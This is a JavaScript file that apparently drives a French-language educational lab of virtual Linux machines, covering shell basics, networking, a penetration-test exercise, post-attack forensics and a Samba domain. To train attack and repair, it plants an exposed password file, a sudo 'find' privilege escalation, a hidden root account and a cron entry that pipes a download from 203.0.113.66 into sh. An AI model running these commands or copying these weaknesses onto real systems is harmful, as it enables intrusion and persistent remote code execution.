// Seydam AI — Machines virtuelles du laboratoire : de petits réseaux d'ordinateurs Linux à prendre en main, avec des objectifs vérifiés
// dans les machines elles-mêmes. Chaque exercice est une paillasse (paillasses.js) : il se pose aussi dans une leçon.
// Une machine = un fil (virtuelles-moteur.js) ; cette page est le seul câble entre elles.
(() => {
  const { paillasse } = Paillasses;
  const b64 = (t) => { let s = ''; for (const o of new TextEncoder().encode(t)) s += String.fromCharCode(o); return btoa(s); };
  const ecrire = (f, t, droits = '644', qui = 'root') => `mkdir -p "$(dirname ${f})"; echo ${b64(t)} | base64 -d > ${f}; chmod ${droits} ${f}; chown ${qui} ${f}`;
  const POSTE = { nom: 'poste', modele: 'poste', ip: 2 };

  // ── Exercices : machines, préparation (commandes), objectifs [texte, indice, vérifications [machine, commande qui doit réussir]] ──
  const EX = {
    linux: { titre: nt('Premiers pas sous Linux'), sous: nt('Fichiers, droits et programmes, dans un vrai terminal.'), ico: 'terminal',
      intro: nt("Tu es « eleve », une personne sans droit d'administrateur. Tape une commande puis Entrée. Pour commencer : ls, pwd, cat bienvenue.txt."),
      machines: [{ ...POSTE, qui: 'eleve' }],
      prepare: () => ({ poste: ['adduser -D eleve', ecrire('/home/eleve/bienvenue.txt', tr('Bienvenue ! Ce fichier est à toi. Un autre, tresor.txt, est caché quelque part dans tes dossiers.') + '\n', '644', 'eleve'),
        ecrire('/home/eleve/.archives/2019/tresor.txt', tr('Bravo, tu sais chercher.') + '\n', '644', 'eleve'), 'chown -R eleve:eleve /home/eleve', ecrire('/usr/local/bin/boucle', '#!/bin/sh\nwhile :; do sleep 1; done\n', '755'), 'su eleve -c "setsid /usr/local/bin/boucle >/dev/null 2>&1 &"'] }),
      buts: [[nt('Crée un dossier « projet » dans ton dossier personnel.'), 'mkdir projet', [['poste', '[ -d /home/eleve/projet ]']]],
        [nt('Écris « bonjour » dans le fichier projet/notes.txt.'), 'echo bonjour > projet/notes.txt', [['poste', 'grep -qi bonjour /home/eleve/projet/notes.txt']]],
        [nt('Rends ce fichier lisible et modifiable par toi seul.'), 'chmod 600 projet/notes.txt ; ls -l projet', [['poste', '[ "$(stat -c %a /home/eleve/projet/notes.txt)" = 600 ]']]],
        [nt('Trouve le fichier caché tresor.txt et copie-le dans projet.'), 'find . -name tresor.txt ; cp … projet/', [['poste', 'cmp -s /home/eleve/projet/tresor.txt /home/eleve/.archives/2019/tresor.txt']]],
        [nt('Un programme nommé « boucle » tourne sans fin. Arrête-le.'), 'ps ; kill …', [['poste', '! pgrep boucle']]]] },
    reseau: { titre: nt('Deux machines sur un réseau'), sous: nt('Adresses, ports, noms et pare-feu.'), ico: 'server',
      intro: nt("Ton poste est 10.0.0.2, le serveur 10.0.0.3. Ils sont reliés par un câble virtuel et ne voient rien d'autre. Commence par : ping -c 3 10.0.0.3."),
      machines: [POSTE, { nom: 'serveur', modele: 'poste', ip: 3 }],
      prepare: () => ({ serveur: [ecrire('/srv/www/index.html', `<h1>${tr('Bienvenue sur le serveur du laboratoire')}</h1>\n<!-- page-accueil -->\n`), ecrire('/srv/admin/index.html', `<h1>${tr('Administration')}</h1>\n<!-- page-admin -->\n`), 'busybox-extras httpd -p 80 -h /srv/www', 'busybox-extras httpd -p 8080 -h /srv/admin'] }),
      buts: [[nt("Depuis ton poste, enregistre la page d'accueil du serveur dans accueil.html."), 'curl -o accueil.html http://10.0.0.3/', [['poste', 'grep -q page-accueil /root/accueil.html']]],
        [nt('Le serveur a un autre port ouvert. Écris son numéro dans port.txt.'), 'nmap 10.0.0.3 ; echo … > port.txt', [['poste', 'grep -qxE " *8080 *" /root/port.txt']]],
        [nt('Donne au serveur le nom « intranet » sur ton poste.'), 'echo "10.0.0.3 intranet" >> /etc/hosts ; ping -c 1 intranet', [['poste', 'ping -c 1 -W 2 intranet | grep -q 10.0.0.3']]],
        [nt('Sur le serveur, ferme ce second port avec le pare-feu. La page d\'accueil doit rester visible.'), 'iptables -A INPUT -p tcp --dport 8080 -j DROP', [['serveur', 'iptables -S INPUT | grep -q 8080 && pgrep -f "httpd -p 8080"'], ['poste', 'curl -s -m 4 http://10.0.0.3/ | grep -q page-accueil && ! curl -s -m 2 http://10.0.0.3:8080/']]]] },
    intrusion: { titre: nt("Test d'intrusion"), sous: nt("Trouver les failles d'une machine d'exercice, puis les réparer."), ico: 'shield',
      intro: nt("Une machine vulnérable se cache dans le réseau 10.0.0.0/24. Elle est à toi : tu as le droit de l'attaquer. Ailleurs, un test d'intrusion demande l'accord écrit du propriétaire."),
      machines: [POSTE, { nom: 'cible', modele: 'poste', ip: 47 }],
      prepare: () => ({ cible: ['adduser -D alice; echo "alice:soleil2024" | chpasswd; grep ^alice: /etc/shadow > /run/avant',
        ecrire('/srv/www/index.html', '<h1>Boutique</h1>\n'), ecrire('/srv/www/robots.txt', 'User-agent: *\nDisallow: /sauvegarde/\n'), ecrire('/srv/www/sauvegarde/index.html', '<a href="acces.txt">acces.txt</a>\n'),
        ecrire('/srv/www/sauvegarde/acces.txt', 'alice : soleil2024\n'), ecrire('/home/alice/message.txt', tr("Le message d'Alice : regarde ce que j'ai le droit de lancer en administrateur.") + '\n', '600', 'alice'),
        ecrire('/root/drapeau.txt', 'SEYDAM{moindre-privilege}\n', '600'), ecrire('/etc/sudoers.d/alice', 'alice ALL=(root) NOPASSWD: /usr/bin/find\n', '440'), 'busybox-extras httpd -p 80 -h /srv/www', 'printf "PasswordAuthentication yes\\nPermitRootLogin no\\n" >> /etc/ssh/sshd_config; $(command -v sshd)'] }),
      buts: [[nt("Découvre l'adresse de la cible et écris-la dans cible.txt, sur ton poste."), 'nmap -sn 10.0.0.0/24 ; echo … > cible.txt', [['poste', 'grep -qx "10.0.0.47 *" /root/cible.txt']]],
        [nt('Son site Internet laisse traîner une sauvegarde. Récupère le fichier acces.txt.'), 'nmap 10.0.0.47 ; curl http://10.0.0.47/robots.txt ; curl -O …', [['poste', 'grep -q soleil2024 /root/acces.txt']]],
        [nt("Entre avec ces identifiants et rapporte message.txt sur ton poste."), 'ssh alice@10.0.0.47 ; scp alice@10.0.0.47:message.txt .', [['poste', '[ -s /root/message.txt ]']]],
        [nt("Dans la session d'Alice, trouve comment lire /root/drapeau.txt et recopie-le dans drapeau.txt, sur ton poste."), 'sudo -l ; sudo find /root -name drapeau.txt -exec cat {} \\;', [['poste', 'grep -q "SEYDAM{moindre-privilege}" /root/drapeau.txt']]],
        [nt('À toi de réparer, dans la fenêtre « cible » : supprime la sauvegarde exposée.'), 'rm -r /srv/www/sauvegarde', [['cible', '! [ -e /srv/www/sauvegarde ]']]],
        [nt("Retire à Alice le droit de lancer find en administrateur et change son mot de passe."), 'rm /etc/sudoers.d/alice ; passwd alice', [['cible', '! sudo -l -U alice | grep -q find'], ['cible', '[ "$(grep ^alice: /etc/shadow)" != "$(cat /run/avant)" ]']]]] },
    enquete: { titre: nt('Enquêter après une attaque'), sous: nt('Lire un journal, retrouver l\'intrus, nettoyer.'), ico: 'search',
      intro: nt("Ce serveur s'est fait attaquer cette nuit. Le journal des connexions est /var/log/auth.log. Écris tes réponses dans le dossier /root/reponses."),
      machines: [{ nom: 'serveur', modele: 'poste', ip: 3 }],
      prepare: () => {
        const L = [], h = (s) => `Mar  3 ${[s / 3600, s / 60 % 60, s % 60].map((x) => String(Math.floor(x)).padStart(2, '0')).join(':')} serveur sshd[${400 + s % 500}]: `;
        for (let i = 0; i < 40; i++) L.push([3000 + i * 97, `${i % 9 ? 'Accepted publickey' : 'Failed password'} for ${['awa', 'moussa', 'lea'][i % 3]} from 10.0.0.${20 + i % 3} port ${40000 + i} ssh2`]);
        for (let i = 0; i < 180; i++) L.push([7500 + i * 2, `Failed password for ${i % 4 ? 'invalid user ' + ['admin', 'test', 'oracle'][i % 3] : 'stage'} from 203.0.113.66 port ${51000 + i} ssh2`]);
        L.push([7870, 'Accepted password for stage from 203.0.113.66 port 51999 ssh2']);
        return { serveur: ['adduser -D stage; adduser -D awa; mkdir -p /root/reponses /etc/crontabs', ecrire('/var/log/auth.log', L.sort((a, b) => a[0] - b[0]).map(([s, t]) => h(s) + t).join('\n') + '\n', '600'),
          'echo "support2:x:0:0:Support:/root:/bin/sh" >> /etc/passwd; echo "support2:!::0:::::" >> /etc/shadow', 'echo "*/5 * * * * wget -q -O- http://203.0.113.66/x | sh" >> /etc/crontabs/root'] };
      },
      buts: [[nt("Quelle adresse a mené l'attaque ? Écris-la dans reponses/ip.txt."), "grep Failed /var/log/auth.log | grep -o 'from [0-9.]*' | sort | uniq -c", [['serveur', 'grep -qx "203.0.113.66 *" /root/reponses/ip.txt']]],
        [nt("Par quel compte l'intrus est-il entré ? Écris-le dans reponses/compte.txt."), "grep Accepted /var/log/auth.log | grep …", [['serveur', 'grep -qx "stage *" /root/reponses/compte.txt']]],
        [nt("Un compte caché a les mêmes droits que root. Supprime-le."), "awk -F: '$3 == 0' /etc/passwd ; vi /etc/passwd", [['serveur', '[ "$(awk -F: \'$3 == 0\' /etc/passwd | wc -l)" = 1 ] && grep -q ^root: /etc/passwd']]],
        [nt("Une tâche programmée rappelle l'intrus toutes les cinq minutes. Retire-la, sans effacer les autres."), 'crontab -l ; crontab -e', [['serveur', '! grep -q 203.0.113.66 /etc/crontabs/root && grep -q periodic /etc/crontabs/root']]],
        [nt('Bloque cette adresse avec le pare-feu.'), 'iptables -A INPUT -s … -j DROP', [['serveur', 'iptables -S INPUT | grep -q "203.0.113.66.*DROP"']]]] },
    annuaire: { titre: nt('Domaine Active Directory'), sous: nt('Comptes, groupes, tickets et règles, sur un vrai contrôleur de domaine.'), ico: 'users',
      intro: nt("Le domaine s'appelle LABO.TEST, son contrôleur dc1 (10.0.0.10). C'est Samba, qui parle les mêmes protocoles qu'un serveur Windows ; les commandes, elles, sont propres à Samba. Certaines prennent une dizaine de secondes."),
      machines: [{ nom: 'dc1', modele: 'domaine', ip: 10 }, POSTE],
      prepare: () => ({ poste: ['echo "10.0.0.10 dc1.labo.test dc1" >> /etc/hosts', ecrire('/etc/krb5.conf', '[libdefaults]\n default_realm = LABO.TEST\n dns_lookup_kdc = false\n dns_lookup_realm = false\n rdns = false\n[realms]\n LABO.TEST = {\n  kdc = 10.0.0.10\n }\n')] }),
      buts: [[nt('Sur dc1, crée le compte « awa » avec le mot de passe de ton choix.'), "samba-tool user create awa 'Bamako-2027!'", [['dc1', 'samba-tool user list | grep -qx awa']]],
        [nt('Crée le groupe « Comptabilite » et ajoutes-y awa.'), 'samba-tool group add Comptabilite ; samba-tool group addmembers Comptabilite awa', [['dc1', 'samba-tool group listmembers Comptabilite | grep -qx awa']]],
        [nt("Sur le poste, connecte awa au domaine : obtiens son ticket Kerberos."), 'kinit awa@LABO.TEST ; klist', [['poste', 'klist | grep -q "awa@LABO.TEST"']]],
        [nt('Sur dc1, exige des mots de passe de 12 caractères au moins.'), 'samba-tool domain passwordsettings show ; samba-tool domain passwordsettings set --min-pwd-length=12', [['dc1', '[ "$(samba-tool domain passwordsettings show | grep -i "minimum password length" | grep -o "[0-9]*$")" -ge 12 ]']]],
        [nt('Un compte de service laisse lire son mot de passe dans sa description. Trouve-le et désactive-le.'), 'samba-tool user list ; samba-tool user show … ; samba-tool user disable …', [['dc1', 'samba-tool user show svc-sauvegarde --attributes=userAccountControl | grep -qE ": (514|546|66050)"']]]] },
  };

  // ── Exercice en cours : un seul à la fois, il survit au redessin de la page ──
  const R = { ex: null, M: [], vue: 0, faits: [], phase: '', zones: new Set(), modeles: null, occupe: false, indices: new Set() };
  const API = '/api/labo/virtuelles';
  const charger = async () => { R.modeles = await api(API); return R.modeles; };
  const besoins = (id) => [...new Set(EX[id].machines.map((m) => m.modele))];
  const modele = (k) => R.modeles?.modeles.find((x) => x.id === k);
  const memoire = (id) => EX[id].machines.reduce((s, m) => s + (modele(m.modele)?.memoire || 0) + 110, 0);
  const mo = (n) => tr('{n} Mo', { n: I18N.number(Math.round(n / 1e6)) });
  const partout = () => { for (const I of [...R.zones]) if (I.el.isConnected) dessiner(I); else R.zones.delete(I); };

  const labo = (m, c, s = 60) => m.file = m.file.catch(() => {}).then(() => new Promise((ok, ko) => {      // une commande à la fois par machine
    if (m.mort) return ko(new Error('arret'));
    const l = [], fin = setTimeout(() => { m.recoit = null; ko(new Error('delai')); }, s * 1000);
    m.recoit = (x) => { const r = /^(.*)FIN(\d+)$/.exec(x); if (!r) return void l.push(x); clearTimeout(fin); m.recoit = null; ok({ code: +r[2], texte: l.join('\n') + r[1] }); };
    m.f.postMessage({ t: 'labo', x: c });
  }));

  function lancer(def, i) {
    const m = { def, file: Promise.resolve(), recoit: null, mort: false, hote: document.createElement('div') }; m.hote.className = 'vm-ecran';
    m.f = new Worker('/ui/virtuelles-moteur.js'); m.term = new Terminal({ fontFamily: getComputedStyle(document.documentElement).getPropertyValue('--mono'), fontSize: 13, lineHeight: 1.2, cursorBlink: true, scrollback: 3000, theme: { background: '#14161a', foreground: '#e8e6e1' } });
    m.fit = new FitAddon.FitAddon(); m.term.loadAddon(m.fit); m.term.onData((x) => m.f.postMessage({ t: 'clavier', x }));
    m.term.attachCustomKeyEventHandler((e) => { const k = e.key.toLowerCase(); if (e.type !== 'keydown' || !e.ctrlKey) return true; if (k === 'c' && m.term.hasSelection()) { navigator.clipboard?.writeText(m.term.getSelection()); m.term.clearSelection(); return false; } if (k === 'v') { return false; } return true; });
    m.term.onResize(({ cols, rows }) => { if (R.phase === 'marche') labo(m, `stty -F /dev/ttyS0 cols ${cols} rows ${rows}`).catch(() => {}); });
    m.pret = new Promise((ok, ko) => { m.f.onmessage = ({ data: d }) => {
      if (d.t === 'ecran') m.term.write(d.b); else if (d.t === 'labo') m.recoit?.(d.l); else if (d.t === 'prete') ok();
      else if (d.t === 'reseau') { for (const a of R.M) if (a !== m && !a.mort) a.f.postMessage(d); } else if (d.t === 'panne') { ko(new Error(d.m)); console.error('machine virtuelle', def.nom, d.m); }
    }; m.f.onerror = (e) => ko(new Error(e.message)); });
    return m;
  }

  async function demarrer(id) {
    if (R.ex) arreter(); const ex = EX[id], S0 = Symbol(); R.session = S0;
    Object.assign(R, { ex: id, vue: Math.max(0, ex.machines.findIndex((m) => m.nom === 'poste')), faits: ex.buts.map(() => false), phase: 'demarre', indices: new Set() });
    R.M = ex.machines.map(lancer); partout();
    try {
      R.M.forEach((m) => m.f.postMessage({ t: 'demarrer', memoire: modele(m.def.modele).memoire, etat: `${API}/fichier/${m.def.modele}.etat.gz?v=${modele(m.def.modele).version}` }));
      const avant = ex.prepare();
      await Promise.all(R.M.map(async (m) => {
        await m.pret; const { nom, ip, qui, modele: mod } = m.def, mac = '02:00:0a:00:00:' + ip.toString(16).padStart(2, '0');
        const base = [`date -u -s @${Math.floor(Date.now() / 1000)} >/dev/null`, ...(mod === 'domaine' ? [] : [`hostname ${nom}; ip link set eth0 down; ip addr flush dev eth0; ip link set eth0 address ${mac}; ip addr add 10.0.0.${ip}/24 dev eth0; ip link set eth0 up; echo "127.0.0.1 localhost ${nom}" > /etc/hosts; printf '#!/bin/sh\\nexec /usr/bin/nmap -n "$@"\\n' > /usr/local/bin/nmap; chmod 755 /usr/local/bin/nmap`])];      // nmap -n : aucun serveur de noms ici, inutile de l'attendre
        for (const c of [...base, ...(avant[nom] || [])]) { const r = await labo(m, c); if (r.code) throw new Error(`${nom} : ${c.slice(0, 60)} → ${r.texte.slice(-200)}`); }
        await labo(m, `echo ${qui || 'root'} > /run/qui; stty -F /dev/ttyS0 cols ${m.term.cols} rows ${m.term.rows}; fuser -k /dev/ttyS0 >/dev/null 2>&1; true`);
      }));
      if (R.session !== S0) return; R.phase = 'marche'; partout(); ajuster();
    } catch (e) { if (R.session !== S0) return; console.error(e); arreter(); toast(tr("Les machines n'ont pas démarré. Ferme d'autres onglets pour libérer de la mémoire, puis réessaie."), { error: true }); }
  }
  function arreter() { for (const m of R.M) { m.mort = true; m.f.terminate(); m.term.dispose(); } Object.assign(R, { ex: null, M: [], phase: '', session: null, occupe: false }); partout(); }
  function ajuster() { const m = R.M[R.vue]; if (m?.hote.isConnected && m.hote.clientWidth) { try { m.fit.fit(); } catch { /* pas encore affiché */ } } }

  async function verifier() {
    if (R.occupe || R.phase !== 'marche') return; const s = R.session, avant = R.faits.filter(Boolean).length; R.occupe = true; partout();
    try { for (const [i, [, , V]] of EX[R.ex].buts.entries()) { let ok = true; for (const [nom, c] of V) { const r = await labo(R.M.find((m) => m.def.nom === nom), c, 90); if (r.code) { ok = false; break; } } if (R.session !== s) return; R.faits[i] = ok; partout(); } } catch (e) { if (R.session === s) toast(tr('La machine ne répond pas. Réessaie dans un instant.'), { error: true }); }
    if (R.session !== s) return; R.occupe = false; partout();
    const n = R.faits.filter(Boolean).length; if (n === R.faits.length) toast(tr('Tous les objectifs sont atteints. Bravo !')); else if (n > avant) toast(tr('{n} objectifs atteints sur {t}.', { n, t: R.faits.length }));
  }

  function aide() {
    const ex = EX[R.ex], m = R.M[R.vue], b = m.term.buffer.active, L = []; for (let i = Math.max(0, b.baseY + b.cursorY - 40); i <= b.baseY + b.cursorY; i++) L.push(b.getLine(i)?.translateToString(true) || '');
    const but = ex.buts[R.faits.indexOf(false)], i = $('#input'); if (!R.zones.size || ![...R.zones].some((z) => z.o.bloc && z.el.isConnected)) { setMode('chat'); newChat(); }
    i.value = `${tr("Je suis sur l'exercice « {t} » du laboratoire. Aide-moi à avancer : explique la notion et donne un indice, pas la réponse complète.", { t: tr(ex.titre) })}\n\n${tr('Contexte')} : ${tr(ex.intro)}\n${but ? `\n${tr('Objectif')} : ${tr(but[0])}\n` : ''}\n${tr('Terminal de « {m} »', { m: m.def.nom })} :\n\`\`\`text\n${L.join('\n').trim().slice(-3000)}\n\`\`\`\n`;
    i.dispatchEvent(new Event('input', { bubbles: true })); i.focus();
  }

  // ── Dessin ──
  function dessiner(I) {
    const z = $('.pl-vue', I.el), id = I.p.id, ex = EX[id]; if (!z) return; const e = R.modeles;
    Paillasses.refaire(I);
    if (!e) { z.innerHTML = `<p class="sub"><span class="spin"></span> ${tr('Chargement…')}</p>`; return; }
    const manque = besoins(id).filter((k) => !modele(k)?.pret), j = e.installation;
    if (R.ex !== id) {
      const liste = `<ol class="vm-buts">${ex.buts.map(([t]) => `<li>${esc(tr(t))}</li>`).join('')}</ol>`, intro = `<p>${esc(tr(ex.intro))}</p>`;
      const bas = e.impossible ? `<p class="fine">${esc(tr(e.impossible))}</p>`
        : j?.status === 'running' ? `<p class="sub"><span class="spin"></span> ${esc(tr(j.file || 'Machines virtuelles'))}${j.total ? ` · ${Math.round(100 * j.done / j.total)} %` : ''}</p><p class="fine">${tr("La préparation du domaine prend quelques minutes, une seule fois. Tu peux faire autre chose.")}</p>`
        : manque.length ? `${j?.status === 'error' ? `<p class="fine pl-faux">${esc(I18N.err ? I18N.err(j) : j.error)}</p>` : ''}${e.peutInstaller ? `<button type="button" class="btn primary" data-pl-a="vm-installer">${icon('download')} ${tr('Installer ({n} à télécharger)', { n: mo(manque.reduce((s, k) => s + modele(k).octets, 0)) })}</button><p class="fine">${tr("Des systèmes Linux libres, venus d'Alpine Linux et vérifiés. Rien n'est installé dans ton ordinateur : tout reste dans Seydam.")}</p>` : `<p class="fine">${tr("Demande à un administrateur de l'installer.")}</p>`}`
        : `<button type="button" class="btn primary" data-pl-a="vm-demarrer">${icon('play')} ${R.ex ? tr("Arrêter l'autre exercice et démarrer celui-ci") : tr('Démarrer les machines')}</button><p class="fine">${tr("Utilise environ {n} de mémoire vive. Les machines n'ont accès ni à Internet, ni à ton réseau, ni à tes fichiers.", { n: mo(memoire(id) * 1048576) })}${e.peutInstaller && !R.ex ? ` <button type="button" class="lien" data-pl-a="vm-retirer">${tr('Retirer les machines du disque')}</button>` : ''}</p>`;
      z.innerHTML = `<div class="vm">${intro}${liste}${bas}</div>`; return;
    }
    if (!$('.vm-marche', z) || !z.contains(R.M[R.vue].hote)) {
      z.innerHTML = `<div class="vm vm-marche"><p>${esc(tr(ex.intro))}</p><div class="vm-onglets" role="tablist"></div><div class="vm-place" dir="ltr"></div><div class="vm-suivi"></div></div>`;
      const m = R.M[R.vue]; $('.vm-place', z).replaceChildren(m.hote); if (!m.ouvert) { m.term.open(m.hote); m.ouvert = true; }
      requestAnimationFrame(ajuster); if (!I.vmVu) { I.vmVu = new ResizeObserver(() => requestAnimationFrame(ajuster)); I.vmVu.observe(z); }
    }
    $('.vm-onglets', z).innerHTML = R.M.map((m, i) => `<button type="button" role="tab" class="chip" data-pl-a="vm-vue" data-i="${i}" aria-selected="${i === R.vue}" aria-pressed="${i === R.vue}">${icon('monitor')} ${esc(m.def.nom)} <small>10.0.0.${m.def.ip}</small></button>`).join('') + (R.phase === 'demarre' ? `<span class="sub"><span class="spin"></span> ${tr('Démarrage…')}</span>` : '');
    $('.vm-suivi', z).innerHTML = `<ol class="vm-buts">${ex.buts.map(([t, ind], i) => `<li class="${R.faits[i] ? 'fait' : ''}"><span class="vm-coche" role="img" aria-label="${R.faits[i] ? tr('Atteint') : tr('À faire')}">${R.faits[i] ? icon('check') : ''}</span><div>${esc(tr(t))}${R.faits[i] ? '' : R.indices.has(i) ? `<code dir="ltr">${esc(ind)}</code>` : ` <button type="button" class="lien" data-pl-a="vm-indice" data-i="${i}">${tr('Indice')}</button>`}</div></li>`).join('')}</ol>
      <div class="row"><button type="button" class="btn primary" data-pl-a="vm-verifier" ${R.phase !== 'marche' || R.occupe ? 'disabled' : ''}>${R.occupe ? '<span class="spin"></span>' : icon('check')} ${tr('Vérifier')}</button><button type="button" class="btn" data-pl-a="vm-aide">${icon('chat')} ${tr("Demander de l'aide")}</button><button type="button" class="btn" data-pl-a="vm-demarrer">${icon('refresh')} ${tr('Recommencer')}</button><button type="button" class="btn" data-pl-a="vm-arreter">${icon('stop')} ${tr('Arrêter')}</button></div>`;
  }
  let suivi = 0;
  function suivre() { clearTimeout(suivi); suivi = setTimeout(async () => { try { await charger(); } catch { /* réessaie */ } partout(); if (R.modeles?.installation?.status === 'running') suivre(); }, 1200); }
  async function agir(I, a, b) {
    const id = I.p.id;
    if (a === 'vm-installer') { try { await api('/api/labo/installer/virtuelles', { json: { modeles: besoins(id) } }); await charger(); partout(); suivre(); } catch (e) { toast(e.message, { error: true }); } }
    else if (a === 'vm-retirer') { if (!b.dataset.sur) { b.dataset.sur = 1; b.textContent = tr("Confirmer l'effacement"); return; } try { await api('/api/labo/installer/virtuelles', { method: 'DELETE' }); await charger(); partout(); } catch (e) { toast(e.message, { error: true }); } }
    else if (a === 'vm-demarrer') demarrer(id);
    else if (a === 'vm-arreter') arreter();
    else if (a === 'vm-verifier') verifier();
    else if (a === 'vm-aide') aide();
    else if (a === 'vm-indice') { R.indices.add(+b.dataset.i); partout(); }
    else if (a === 'vm-vue') { R.vue = +b.dataset.i; partout(); R.M[R.vue].term.focus(); }
  }
  for (const [id, ex] of Object.entries(EX)) paillasse(id, 'systemes', ex.ico, ex.titre, ex.sous, [], () => ({ vals: R.ex === id ? [[nt('Objectifs atteints'), `${R.faits.filter(Boolean).length} / ${R.faits.length}`]] : [] }), {
    monter: (z, I) => { R.zones.add(I); setTimeout(() => dessiner(I)); if (!R.modeles) charger().then(() => { partout(); if (R.modeles.installation?.status === 'running') suivre(); }).catch((e) => { z.innerHTML = `<p class="fine">${esc(e.message)}</p>`; }); }, agir });
  window.Virtuelles = { EX, R, demarrer, arreter, labo: (nom, c, s) => labo(R.M.find((m) => m.def.nom === nom), c, s), verifier };
})();
